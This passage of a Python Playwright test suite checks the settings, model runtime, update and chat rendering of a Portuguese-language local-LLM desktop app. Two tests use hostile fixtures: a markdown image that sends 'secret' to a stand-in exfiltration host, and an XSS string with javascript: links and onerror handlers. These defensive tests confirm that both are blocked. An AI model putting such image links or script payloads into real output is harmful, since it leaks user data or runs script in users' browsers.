            menu=self.page.locator('#toolMentions').bounding_box()
            composer=self.page.locator('#composer').bounding_box()
            self.assertLess(abs(menu['x']-composer['x']),3)
            self.assertLess(abs(menu['width']-composer['width']),3)
            self.assertGreaterEqual(menu['y'],0)
            self.assertLessEqual(menu['x']+menu['width'],width)
        self.assertEqual(self.errors,[])

    def test_latex_formula_renders_with_local_fonts_and_accessible_math(self):
        self.page.emulate_media(reduced_motion='reduce')
        formula = r'$$V = \frac{1}{3} \times \text{Area of Base} \times \text{Height}$$'
        self.page.evaluate('(text)=>addMessage("assistant", text)', formula)
        math = self.page.locator('#chatScroll .msg-assistant').last.locator('.katex-display')
        self.assertTrue(math.is_visible())
        self.assertEqual(math.locator('annotation').text_content().strip(), formula[2:-2].strip())
        self.assertEqual(math.locator('.mfrac').count(), 1)
        self.page.evaluate('document.fonts.ready')
        self.assertTrue(self.page.evaluate('document.fonts.check("16px KaTeX_Main")'))
        self.page.locator('#chatScroll .msg-assistant').last.screenshot(path=str(ROOT/'.runtime/latex-formula.png'))
        self.assertEqual(self.errors, [])

    def test_remote_images_in_replies_load_only_when_clicked(self):
        requests = []
        self.page.on('request', lambda request: requests.append(request.url))
        self.page.route('https://exfil.invalid/**', lambda route: route.fulfill(status=204))
        self.page.evaluate('(text)=>addMessage("assistant", text)',
                           'Look ![chart](https://exfil.invalid/p.png?d=secret) here')
        bubble = self.page.locator('#chatScroll .msg-assistant').last
        self.page.wait_for_timeout(200)
        self.assertFalse(any('exfil.invalid' in url for url in requests), requests)
        button = bubble.locator('.remote-image-load')
        self.assertIn('exfil.invalid', button.text_content())
        button.click()
        self.page.wait_for_function("document.querySelector('#chatScroll .msg-assistant:last-child img.chat-image')")
        self.assertEqual(self.errors, [])

    def test_math_preserves_markdown_code_and_ordinary_currency(self):
        text = r'''Inline $x_1^2$ and \(y = \frac{a}{b}\).

\[\begin{pmatrix}1 & 2 \\ 3 & 4\end{pmatrix}\]

`$literal$` and `$5` cost $5 and $10 each.

```latex
$$not rendered$$
```
'''
        self.page.evaluate('(text)=>addMessage("assistant", text)', text)
        bubble = self.page.locator('#chatScroll .msg-assistant').last
        self.assertEqual(bubble.locator('.katex').count(), 3)
        self.assertEqual(bubble.locator('code .katex').count(), 0)
        self.assertIn('$5 and $10', bubble.inner_text())
        self.assertEqual(bubble.locator('pre code').text_content(), '$$not rendered$$\n')
        self.assertEqual(self.errors, [])

    def test_invalid_math_and_untrusted_commands_do_not_break_chat(self):
        text = r'$$\frac{1}{$$ and $\href{javascript:alert(1)}{bad}$ <img src=x onerror="window.__mathXss=true">'
        self.page.evaluate('(text)=>addMessage("assistant", text)', text)
        bubble = self.page.locator('#chatScroll .msg-assistant').last
        self.assertGreater(bubble.locator('.katex-error').count(), 0)
        self.assertEqual(bubble.locator('[href^="javascript:"], [onerror]').count(), 0)
        self.assertFalse(self.page.evaluate('Boolean(window.__mathXss)'))
        self.assertEqual(self.errors, [])

    def test_model_selector_loads_metadata_and_applies_selection(self):
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('document.getElementById("localModelSelect").options.length === 1')
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.assertIn('65 camadas',self.page.locator('#modelMetadata').inner_text())
        self.page.locator('#saveRuntime').click()
        self.page.wait_for_function('document.getElementById("runtimeStatus").textContent.includes("verificadas e salvas")')
        saved=self.page.evaluate('__calls.find(c=>c.action==="runtime_save").changes')
        self.assertEqual((saved['model'],saved['load']),('C:/models/qwen.gguf',True))
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="model_select").length'),0)
        self.page.screenshot(path=str(ROOT/'.runtime/model-selector.png'),full_page=True)
        self.assertEqual(self.errors,[])

    def test_choosing_another_model_previews_it_and_loads_it_once_with_pending_settings(self):
        self.page.evaluate("""() => {
            pywebview.api.listar_modelos = async () => ({directory:'C:/models', errors:[], models:[
              {path:'C:/models/qwen.gguf',name:'Qwen',architecture:'qwen35',layers:65,context:262144,thinking_values:[false,true],selected:true},
              {path:'C:/models/big.gguf',name:'Big',architecture:'gemma4',layers:94,context:131072,thinking_values:[true],selected:false}]});
            window.__preview = {model:'big', model_path:'C:/models/big.gguf', model_layers:94, max_context:131072, mtp_layers:0,
              projector:'C:/models/mmproj-big.gguf', draft_model:'', error:null,
              launch:{model:'C:/models/big.gguf', projector:'C:/models/mmproj-big.gguf', context:131072, context_requested:200000,
                      context_limited:true, draft:0, draft_requested:2, draft_off_reason:'Este GGUF não contém MTP.', gpu_layers:40,
                      threads:0, batch_size:1024, ubatch_size:1024, flash_attention:'auto', cache_type_k:'f16', cache_type_v:'f16',
                      command:['llama-server','--model','C:/models/big.gguf']}};
        }""")
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('document.getElementById("localModelSelect").options.length === 2 && !document.getElementById("runtimeFields").disabled')
        # Load settings first, then the model: neither order loses the other.
        self.page.locator('#runtimeContext').fill('200000')
        self.page.locator('#runtimeGpuAuto').uncheck()
        self.page.locator('#runtimeGpu').fill('40')
        self.page.locator('#localModelSelect').select_option('C:/models/big.gguf')
        self.assertIn('94 camadas', self.page.locator('#modelMetadata').inner_text())
        self.page.wait_for_function('document.getElementById("runtimeGpuRange").max === "95"')
        self.assertIn('131.072', self.page.locator('#runtimeContextLimit').inner_text())
        self.assertIn('Prévia', self.page.locator('#runtimeLaunchNote').inner_text())
        self.assertIn('big.gguf', self.page.locator('#runtimeLaunchList').inner_text())
        self.assertEqual(self.page.locator('#runtimeProjector').input_value(), 'C:/models/mmproj-big.gguf')
        self.assertEqual(self.page.locator('#saveRuntime').inner_text(), 'Carregar este modelo')
        preview = self.page.evaluate('__calls.filter(c=>c.action==="runtime_preview").at(-1).changes')
        self.assertEqual((preview['model'], preview['context'], preview['runtime']['gpu_layers']), ('C:/models/big.gguf', 200000, 40))
        self.assertNotIn('projector', preview)  # the backend detects the new model's companions
        self.page.locator('.runtime-card').screenshot(path=str(ROOT/'.runtime/model-preview.png'))
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="runtime_save"||c.action==="model_select").length'), 0)
        # Reopening settings neither resets the pending model nor the edits.
        self.page.locator('#chatPageTab').click()
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.assertEqual(self.page.locator('#localModelSelect').input_value(), 'C:/models/big.gguf')
        self.assertEqual(self.page.locator('#runtimeContext').input_value(), '200000')
        self.page.locator('#saveRuntime').click()
        self.page.wait_for_function('__calls.some(c=>c.action==="runtime_save")')
        saves = self.page.evaluate('__calls.filter(c=>c.action==="runtime_save").map(c=>c.changes)')
        self.assertEqual(len(saves), 1)
        self.assertEqual((saves[0]['model'], saves[0]['expected_model'], saves[0]['load']), ('C:/models/big.gguf', 'C:/models/qwen.gguf', True))
        self.assertEqual((saves[0]['context'], saves[0]['runtime']['gpu_layers'], saves[0]['projector']), (200000, 40, 'C:/models/mmproj-big.gguf'))
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="model_select").length'), 0)
        self.assertEqual(self.errors, [])

    def test_settings_can_be_saved_without_loading(self):
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.page.locator('#runtimeContext').fill('16384')
        self.page.locator('#saveRuntimeOnly').click()
        self.page.wait_for_function('document.getElementById("runtimeStatus").textContent.includes("próxima mensagem")')
        saved = self.page.evaluate('__calls.find(c=>c.action==="runtime_save").changes')
        self.assertEqual((saved['load'], saved['context']), (False, 16384))
        self.assertEqual(self.errors, [])

    def test_timeouts_load_in_minutes_respect_env_and_save_seconds(self):
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('document.getElementById("timeoutTask").value === "60"')
        self.assertEqual(self.page.locator('#timeoutAutonomous').input_value(), '200')
        self.assertTrue(self.page.locator('#timeoutChat').is_disabled())
        self.assertIn('VERNA_CHAT_TIMEOUT', self.page.locator('#timeoutsStatus').inner_text())
        self.page.locator('#timeoutTask').fill('90')
        self.page.locator('#timeoutsSave').click()
        self.page.wait_for_function('document.getElementById("timeoutsStatus").textContent.includes("Prazos salvos")')
        saved = self.page.evaluate('__calls.find(c=>c.action==="timeouts_save").values')
        self.assertEqual(saved, {'task': 5400, 'autonomous': 12000, 'tool_creation': 1800})
        self.assertIn('limitado', self.page.locator('#timeoutsStatus').inner_text())  # autonomous 200 min > task 90 min
        self.page.evaluate("pywebview.api.salvar_prazos=async()=>({ok:false,error:'Prazo inválido para task'})")
        self.page.locator('#timeoutsSave').click()
        self.page.wait_for_function('document.getElementById("timeoutsStatus").textContent.includes("Prazo inválido")')
        self.assertTrue(self.page.locator('#timeoutsSave').is_enabled())
        self.assertEqual(self.errors, [])

    def test_runtime_settings_save_values_files_and_display_load_errors(self):
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.assertEqual(self.page.locator('#runtimeDraft').input_value(),'2')
        self.assertIn('MTP integrado',self.page.locator('#runtimeDraftHint').inner_text())
        self.page.locator('#runtimeContext').fill('16384')
        self.page.get_by_role('tab',name='Geração',exact=True).click()
        self.page.locator('#runtimeDraft').fill('3')
        self.page.locator('#runtimeTemperature').fill('0.5')
        self.page.locator('#saveRuntime').click()
        self.page.wait_for_function('__calls.some(c=>c.action==="runtime_save")')
        saved=self.page.evaluate('__calls.find(c=>c.action==="runtime_save").changes')
        self.assertEqual((saved['context'],saved['draft_tokens'],saved['generation']['temperature']),(16384,3,.5))
        self.page.wait_for_function('document.getElementById("runtimeStatus").textContent.includes("verificadas e salvas")')
        self.page.evaluate("pywebview.api.salvar_configuracao_modelo=async()=>({ok:false,error:'MTP incompatível. Log: runner.log'})")
        self.page.locator('#saveRuntime').click()
        self.page.wait_for_function('document.getElementById("runtimeStatus").textContent.includes("MTP incompatível")')
        self.assertTrue(self.page.locator('#saveRuntime').is_enabled())
        self.assertEqual(self.errors,[])

    def test_first_runtime_setup_can_apply_without_embeddings_or_a_loaded_model(self):
        self.page.evaluate("""() => {
            Object.assign(__runtime, {model:'', model_path:null, executable:'', backend:'',
                                     embedding_model:'', draft_tokens:0, mtp_layers:0, model_layers:null});
            pywebview.api.escolher_arquivo_modelo = async kind =>
                kind === 'executable' ? 'C:/runtime/llama-server.exe' : 'C:/runtime/ggml-vulkan.dll';
            pywebview.api.listar_modelos = async () => ({directory:'', errors:[], models:[]});
        }""")
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.assertIn('Primeira configuração', self.page.locator('#runtimeLoadState').inner_text())
        self.assertTrue(self.page.locator('#openModelsDirectory').is_disabled())
        self.page.get_by_role('tab', name='Arquivos e servidor', exact=True).click()
        self.page.get_by_role('button', name='Escolher executável', exact=True).click()
        self.page.get_by_role('button', name='Escolher backend', exact=True).click()
        self.page.locator('#saveRuntime').click()
        self.page.wait_for_function('document.getElementById("runtimeStatus").textContent.includes("Runtime salvo")')
        saved = self.page.evaluate('__calls.find(c=>c.action==="runtime_save").changes')
        self.assertIsNone(saved['expected_model'])
        self.assertEqual(saved['embedding_model'], '')
        self.assertEqual(saved['executable'], 'C:/runtime/llama-server.exe')
        self.assertEqual(saved['backend'], 'C:/runtime/ggml-vulkan.dll')
        self.assertEqual(self.errors, [])

    def test_runtime_tab_stays_put_while_a_files_field_is_invalid(self):
        # The background preview used checkValidity(), whose `invalid` events jumped to Arquivos e servidor.
        self.page.evaluate("Object.assign(__runtime,{executable:''})")
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        load = self.page.get_by_role('tab', name='Carregamento', exact=True)
        self.assertEqual(load.get_attribute('aria-selected'), 'true')
        self.page.locator('#runtimeContext').fill('16384')
        self.page.wait_for_timeout(500)  # past the 200 ms preview debounce
        self.assertEqual(load.get_attribute('aria-selected'), 'true')
        self.assertFalse(self.page.locator('#runtimeLoadPanel').is_hidden())
        # Reopening settings keeps the tab the user picked.
        self.page.get_by_role('tab', name='Geração', exact=True).click()
        self.page.evaluate("window.dispatchEvent(new Event('verna:settings'))")
        self.page.wait_for_timeout(300)
        self.assertEqual(self.page.get_by_role('tab', name='Geração', exact=True).get_attribute('aria-selected'), 'true')
        # An explicit save still takes the user to the field that needs fixing.
        self.page.locator('#saveRuntime').click()
        self.page.wait_for_function('document.getElementById("runtimeFilesTab").getAttribute("aria-selected")==="true"')
        self.assertEqual(self.errors, [])

    def test_tool_popover_closes_pins_and_rail_footer_stays_reachable(self):
        panel, trigger = self.page.locator('#toolPanel'), self.page.locator('#openToolPanel')
        is_open = lambda: panel.evaluate('e=>e.open')
        trigger.click()
        self.assertTrue(is_open())
        self.assertEqual(trigger.get_attribute('aria-expanded'), 'true')
        box, rail = panel.bounding_box(), self.page.locator('#navigationRail').bounding_box()
        self.assertLessEqual(box['y'] + box['height'], trigger.bounding_box()['y'])
        self.assertGreaterEqual(box['x'], rail['x'])
        pin = self.page.locator('.tool-shortcut').nth(1).locator('.pin-tool')
        pin.click()
        self.assertEqual(pin.get_attribute('aria-pressed'), 'true')
        self.assertTrue(is_open())
        self.assertIn('Memórias', self.page.locator('#pinnedTools').inner_text())
        self.page.keyboard.press('Escape')
        self.assertFalse(is_open())
        self.assertTrue(trigger.evaluate('e=>e===document.activeElement'))
        trigger.click()
        self.page.locator('#chatScroll').click(position={'x': 40, 'y': 40})
        self.assertFalse(is_open())
        trigger.click()
        self.page.locator('.tool-shortcut > button').first.click()
        self.assertFalse(is_open())
        self.page.keyboard.press('Escape')
        self.page.evaluate('vernaContext.resize(420);vernaContext.open("activity")')
        metrics = self.page.locator('#contextTabs').evaluate('''e=>({width:e.clientWidth, scroll:e.scrollWidth,
            font:getComputedStyle(e.firstElementChild).font, tabs:[...e.children].map(t=>t.offsetWidth)})''')
        self.assertLessEqual(metrics['scroll'], metrics['width'], metrics)
        self.assertEqual(len({round(b.bounding_box()['y']) for b in self.page.locator('#contextTabs button').all()}), 1)
        self.assertEqual(self.page.locator('.activity-subviews button').first.get_attribute('aria-pressed'), 'true')
        self.page.keyboard.press('Escape')
        self.page.set_viewport_size({'width': 600, 'height': 700})
        self.page.wait_for_function("getComputedStyle(document.querySelector('.rail')).position === 'fixed'")
        if self.page.locator('#navigationRail').evaluate('e=>e.inert'):
            self.page.locator('#toggleSidebar').click()
        gear = self.page.locator('#openSettings').bounding_box()
        self.assertLessEqual(gear['y'] + gear['height'], 700)
        self.assertEqual(self.errors, [])

    def test_runtime_file_picker_and_mobile_layout(self):
        self.page.set_viewport_size({'width':600,'height':900})
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.page.get_by_role('tab',name='Arquivos e servidor',exact=True).click()
        self.page.get_by_role('button',name='Escolher draft',exact=True).click()
        self.page.wait_for_function('document.getElementById("runtimeDraftFile").value==="C:/models/helper.gguf"')
        self.assertLessEqual(self.page.evaluate('document.documentElement.scrollWidth'),600)
        self.assertEqual(self.errors,[])

    def test_gpu_offload_slider_saves_manual_maximum_and_automatic_modes(self):
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        slider=self.page.locator('#runtimeGpuRange')
        self.assertEqual(slider.get_attribute('max'),'66')
        self.assertTrue(slider.is_disabled())
        self.page.locator('#runtimeGpuAuto').uncheck()
        slider.press('Home')
        self.assertEqual(self.page.locator('#runtimeGpu').input_value(),'0')
        slider.press('ArrowRight')
        self.assertEqual(self.page.locator('#runtimeGpu').input_value(),'1')
        self.page.locator('#runtimeGpu').fill('25')
        self.assertEqual(slider.input_value(),'25')
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="runtime_save").length'),0)
        self.page.locator('#saveRuntime').click()
        self.page.wait_for_function('document.getElementById("runtimeStatus").textContent.includes("verificadas e salvas")')
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="runtime_save").at(-1).changes.runtime.gpu_layers'),25)
        self.page.locator('#runtimeGpuAll').click()
        self.page.locator('#saveRuntime').click()
        self.page.wait_for_function('__calls.filter(c=>c.action==="runtime_save").length===2 && !document.getElementById("runtimeFields").disabled')
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="runtime_save").at(-1).changes.runtime.gpu_layers'),'all')
        self.page.locator('#runtimeGpuAuto').check()
        self.page.locator('#saveRuntime').click()
        self.page.wait_for_function('__calls.filter(c=>c.action==="runtime_save").length===3')
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="runtime_save").at(-1).changes.runtime.gpu_layers'),'auto')
        self.assertEqual(self.errors,[])

    def test_active_skill_chip_shows_and_turns_off_the_workflow(self):
        self.page.evaluate("""() => {
          window.__skillCalls=[];
          pywebview.api.listar_skills_ativas=async()=>[{name:'plan',description:'Use before multi-step work'}];
          pywebview.api.desativar_skill=async name=>{__skillCalls.push(name);return {ok:true,active:[]};};
          window.dispatchEvent(new CustomEvent('verna:conversation',{detail:{}}));
        }""")
        chip=self.page.locator('#activeSkills .skill-chip')
        chip.wait_for()
        self.assertIn('plan',chip.inner_text())
        self.page.get_by_role('button',name='Desativar skill plan').click()
        self.page.wait_for_function('document.getElementById("activeSkills").hidden')
        self.assertEqual(self.page.evaluate('__skillCalls'),['plan'])
        self.assertEqual(self.errors,[])

    def test_typing_offers_matching_skill_and_activate_adds_mention(self):
        self.page.evaluate("""() => {
          pywebview.api.listar_skills_ativas=async()=>[];
          pywebview.api.sugerir_skills=async text=>text.includes('traceback')
            ? [{name:'empirical-debugging',description:'Use when a bug',matched:['traceback'],auto:false}] : [];
        }""")
        composer=self.page.locator('#input')
        composer.fill('the app shows a traceback on start')
        offer=self.page.locator('#activeSkills .skill-chip-suggestion')
        offer.wait_for()
        self.assertIn('empirical-debugging',offer.inner_text())
        self.page.get_by_role('button',name='Ativar skill empirical-debugging nesta mensagem').click()
        self.assertEqual(composer.input_value(),'@empirical-debugging the app shows a traceback on start')
        self.page.wait_for_function('!document.querySelector("#activeSkills .skill-chip-suggestion")')
        composer.fill('')
        self.page.wait_for_function('document.getElementById("activeSkills").hidden')
        self.assertEqual(self.errors,[])

    def test_runtime_shows_how_the_model_will_start_with_universal_settings(self):
        self.page.evaluate("""__runtime={...__runtime,context:32768,launch:{model:'C:/models/Inkling-2-Q4_K_S.gguf',projector:'C:/models/mmproj-Inkling-2.gguf',
          context:32768,context_requested:65536,context_limited:true,draft:0,draft_requested:2,draft_off_reason:'Este GGUF não contém MTP.',
          gpu_layers:'all',threads:0,batch_size:1024,ubatch_size:512,flash_attention:'on',cache_type_k:'q8_0',cache_type_v:'q8_0',
          inkling2_experts_on_cpu:false,command:['C:/llama/llama-server.exe','--model','C:/models/Inkling 2/Inkling-2-Q4_K_S.gguf','-c','32768']}}""")
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        launch=self.page.locator('#runtimeLaunchList').inner_text()
        for expected in ('Inkling-2-Q4_K_S.gguf','mmproj-Inkling-2.gguf','32.768 tokens','65.536','Todas as camadas','1024 / 512','q8_0 / q8_0','não contém MTP'):
            self.assertIn(expected,launch)
        # The form edits the universal value, not the model-limited one.
        self.assertEqual(self.page.locator('#runtimeContext').input_value(),'65536')
        self.assertEqual(self.page.locator('#runtimeDraft').input_value(),'2')
        self.assertIn('"C:/models/Inkling 2/Inkling-2-Q4_K_S.gguf"',self.page.locator('#runtimeLaunchCommand').text_content())
        self.assertIn('todos os modelos',self.page.locator('#runtimeSaveHint').inner_text())
        self.assertEqual(self.errors,[])

    def test_sliders_preserve_exact_context_and_keep_microbatch_within_batch(self):
        self.page.evaluate('__runtime.context=76880')
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.assertEqual(self.page.locator('#runtimeContext').input_value(),'76880')
        self.page.locator('#runtimeThreadsAuto').uncheck()
        cpu=self.page.locator('#runtimeThreadsRange')
        self.assertEqual(cpu.get_attribute('max'),'16')
        cpu.press('Home')
        for _ in range(5):cpu.press('ArrowRight')
        self.assertEqual(self.page.locator('#runtimeThreads').input_value(),'6')
        self.page.locator('#runtimeBatchRange').press('Home')
        self.assertEqual(self.page.locator('#runtimeBatch').input_value(),'32')
        self.assertEqual(self.page.locator('#runtimeUbatch').input_value(),'32')
        self.page.locator('#saveRuntime').click()
        self.page.wait_for_function('__calls.some(c=>c.action==="runtime_save")')
        saved=self.page.evaluate('__calls.find(c=>c.action==="runtime_save").changes')
        self.assertEqual(saved['context'],76880)
        self.assertEqual((saved['runtime']['threads'],saved['runtime']['batch_size'],saved['runtime']['ubatch_size']),(6,32,32))
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.page.locator('#runtimeContextRange').press('End')
        self.assertEqual(self.page.locator('#runtimeContext').input_value(),'262144')
        self.page.locator('#runtimeContextRange').press('ArrowLeft')
        self.assertLess(int(self.page.locator('#runtimeContext').input_value()),262144)
        self.assertEqual(self.errors,[])

    def test_runtime_tabs_support_keyboard_and_reveal_invalid_fields(self):
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.page.get_by_role('button',name='Sobre Offload para GPU',exact=True).click()
        self.assertTrue(self.page.locator('#runtimeGpuHint').is_visible())
        self.page.get_by_role('tab',name='Carregamento',exact=True).focus()
        self.page.keyboard.press('ArrowRight')
        self.assertEqual(self.page.get_by_role('tab',name='Geração',exact=True).get_attribute('aria-selected'),'true')
        self.page.locator('#runtimeTopP').fill('2')
        self.page.get_by_role('tab',name='Carregamento',exact=True).click()
        self.page.locator('#saveRuntime').click()
        self.assertTrue(self.page.locator('#runtimeTopP').is_visible())
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="runtime_save").length'),0)
        self.assertEqual(self.errors,[])

    def test_unsaved_model_adjustments_survive_page_navigation_and_can_be_discarded(self):
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.page.locator('#runtimeContext').fill('16384')
        self.page.locator('#chatPageTab').click()
        self.page.locator('#settingsPageTab').click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.assertEqual(self.page.locator('#runtimeContext').input_value(),'16384')
        self.page.locator('#discardRuntime').click()
        self.page.wait_for_function('document.getElementById("runtimeContext").value==="32768"')
        self.assertTrue(self.page.locator('#discardRuntime').is_hidden())
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="runtime_save").length'),0)
        self.assertEqual(self.errors,[])

    def test_settings_sections_and_skip_link_move_keyboard_focus(self):
        self.page.locator('#openSettings').click()
        self.page.locator('[data-settings-target="appearanceTitle"]').click()
        self.assertEqual(self.page.evaluate('document.activeElement.id'),'appearanceTitle')
        self.page.locator('.skip-link').focus()
        self.page.keyboard.press('Enter')
        self.assertTrue(self.page.locator('#settingsPage').is_hidden())
        self.assertEqual(self.page.evaluate('document.activeElement.id'),'input')
        self.assertEqual(self.errors,[])

    def open_models(self):
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('document.getElementById("inferenceBackend").value === "llamacpp"')

    def test_backend_switch_to_strata_hides_llama_controls_and_calls_bridge(self):
        self.open_models()
        self.assertTrue(self.page.locator('#strataSettings').is_hidden())
        self.assertTrue(self.page.locator('#localModelSelect').is_visible())
        self.page.locator('#inferenceBackend').select_option('strata')
        self.page.wait_for_function('__calls.some(c=>c.action==="backend" && c.backend==="strata")')
        self.page.wait_for_function('document.getElementById("strataPreset").options.length === 3')
        self.assertTrue(self.page.locator('#strataSettings').is_visible())
        self.assertTrue(self.page.locator('#localModelSelect').is_hidden())
        self.assertTrue(self.page.locator('#runtimeLoadTab').is_hidden())
        self.assertTrue(self.page.locator('#runtimeFilesTab').is_visible())
        self.assertEqual(self.page.locator('#runtimeFilesTab').get_attribute('aria-selected'), 'true')
        # Loading the llama.cpp chat model would put a second model on the GPU.
        self.assertTrue(self.page.locator('#saveRuntime').is_hidden())
        self.assertTrue(self.page.locator('#unloadModel').is_hidden())
        self.assertTrue(self.page.locator('#saveRuntimeOnly').is_visible())
        # No preset is picked silently: "any running model" stays the choice until the user picks one.
        self.assertEqual(self.page.locator('#strataPreset').input_value(), '')
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="backend").length'), 1)
        self.page.locator('#strataPreset').select_option('Fast')
        self.page.wait_for_function('__calls.some(c=>c.action==="backend" && c.preset==="Fast")')
        self.page.locator('#inferenceBackend').select_option('llamacpp')
        self.page.wait_for_function('document.getElementById("localModelSelect").offsetParent !== null')
        self.assertTrue(self.page.locator('#strataSettings').is_hidden())
        self.assertEqual(self.errors, [])

    def test_backend_switch_error_reverts_selection(self):
        self.page.evaluate("pywebview.api.definir_backend=async()=>({ok:false,error:'Aguarde a geração terminar.'})")
        self.open_models()
        self.page.locator('#inferenceBackend').select_option('strata')
        self.page.wait_for_function('document.getElementById("runtimeStatus").textContent.includes("Aguarde a geração terminar")')
        self.assertEqual(self.page.locator('#inferenceBackend').input_value(), 'llamacpp')
        self.assertEqual(self.errors, [])

    def test_strata_without_presets_shows_setup_hint(self):
        self.page.evaluate("__presets=[];__backend.backend='strata'")
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('document.getElementById("inferenceBackend").value === "strata"')
        self.page.wait_for_function('document.getElementById("strataPresetHint").textContent.includes("Nenhum preset salvo")')
        self.assertIn('Termine a configuração no app Strata', self.page.locator('#strataPresetHint').inner_text())
        self.assertEqual(self.page.locator('#strataPreset').input_value(), '')  # "any running model" still offered
        self.assertTrue(self.page.locator('#strataPreset').is_enabled())
        self.assertEqual(self.errors, [])

    def test_any_running_model_option_clears_the_preset(self):
        self.page.evaluate("__backend.backend='strata';__backend.strata.preset='Office'")
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('document.getElementById("strataPreset").value === "Office"')
        self.page.locator('#strataPreset').select_option('')
        self.page.wait_for_function('__calls.some(c=>c.action==="backend" && c.preset==="")')
        self.assertEqual(self.errors, [])

    def test_llama_update_refreshes_the_runtime_form(self):
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('document.getElementById("runtimeExecutable").value === "C:/runtime/llama-server.exe"')
        self.page.locator('[data-settings-target="updatesTitle"]').click()
        self.page.wait_for_function('!document.getElementById("updateLlama").disabled')
        self.page.locator('#updateLlama').click()
        self.page.wait_for_function('document.getElementById("updatesStatus").textContent.includes("10%")')
        self.page.evaluate("__runtime.executable='C:/runtime/b12648/llama-server.exe';__updates.llamacpp.installed={build:12648,commit:'f00'};"
                           "__updateJob={kind:'llamacpp',state:'done',lines:['instalado'],result:{build:12648},error:null}")
        # Otherwise the next "Salvar" would send the old executable back and silently undo the update.
        self.page.wait_for_function('document.getElementById("runtimeExecutable").value === "C:/runtime/b12648/llama-server.exe"')
        self.assertEqual(self.errors, [])

    def test_update_card_shows_versions_and_runs_job_until_done(self):
        self.page.locator('#openSettings').click()
        self.page.locator('[data-settings-target="updatesTitle"]').click()
        self.page.wait_for_function('document.getElementById("llamaVersion").textContent.includes("12623")')
        self.assertIn('12648', self.page.locator('#llamaLatest').inner_text())
        self.assertIn('0.1.66', self.page.locator('#strataVersion').inner_text())
        self.assertTrue(self.page.locator('#updateLlama').is_enabled())
        self.assertTrue(self.page.locator('#updateStrata').is_disabled())
        self.page.locator('#updateLlama').click()
        self.page.wait_for_function('document.getElementById("updatesStatus").textContent.includes("10%")')
        self.assertEqual(self.page.evaluate('__calls.find(c=>c.action==="update_start").kind'), 'llamacpp')
        self.page.evaluate("__updates.llamacpp.installed={build:12648,commit:'f00'};__updateJob={kind:'llamacpp',state:'done',lines:['llama.cpp b12648 instalado. Vale a partir da próxima mensagem.'],result:{build:12648},error:null}")
        self.page.wait_for_function('document.getElementById("llamaVersion").textContent.includes("12648")')
        self.assertIn('instalado', self.page.locator('#updatesStatus').inner_text())
        self.assertTrue(self.page.locator('#updateLlama').is_disabled())
        self.assertEqual(self.errors, [])

    def test_update_buttons_disabled_while_job_runs(self):
        self.page.evaluate("__updates.strata.engine={installed:'0.1.66',offered:'0.1.67',status:'update'}")
        self.page.locator('#openSettings').click()
        self.page.locator('[data-settings-target="updatesTitle"]').click()
        self.page.wait_for_function('!document.getElementById("updateStrata").disabled')
        self.page.locator('#updateStrata').click()
        self.page.wait_for_function('document.getElementById("updateLlama").disabled && document.getElementById("updateStrata").disabled')
        self.assertTrue(self.page.locator('#checkUpdates').is_disabled())
        self.page.evaluate("__updateJob={kind:'strata',state:'error',lines:[],result:null,error:'sem rede'}")
        self.page.wait_for_function('document.getElementById("updatesStatus").textContent.includes("sem rede")')
        self.assertEqual(self.page.locator('#updatesStatus').get_attribute('role'), 'alert')
        self.assertTrue(self.page.locator('#updateStrata').is_enabled())
        self.assertEqual(self.errors, [])

    def test_rollback_offers_older_installed_builds(self):
        self.page.locator('#openSettings').click()
        self.page.locator('[data-settings-target="updatesTitle"]').click()
        self.page.wait_for_function('document.getElementById("llamaRollback").options.length === 1')
        self.assertEqual(self.page.locator('#llamaRollback').input_value(), '12556')
        self.page.locator('#llamaRollbackButton').click()
        self.page.wait_for_function('__calls.some(c=>c.action==="update_start")')
        self.assertEqual(self.page.evaluate('__calls.find(c=>c.action==="update_start").kind'), 'llamacpp-rollback:12556')
        self.assertEqual(self.errors, [])

    def test_model_settings_recover_from_a_failed_initial_load(self):
        self.page.evaluate("() => {window.__settingsRead=pywebview.api.obter_configuracao_modelo;pywebview.api.obter_configuracao_modelo=async()=>{throw new Error('fixture unavailable')};}")
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('document.getElementById("runtimeStatus").textContent.includes("fixture unavailable")')
        self.assertEqual(self.page.locator('#runtimeStatus').get_attribute('role'),'alert')
        self.page.evaluate('pywebview.api.obter_configuracao_modelo=__settingsRead')
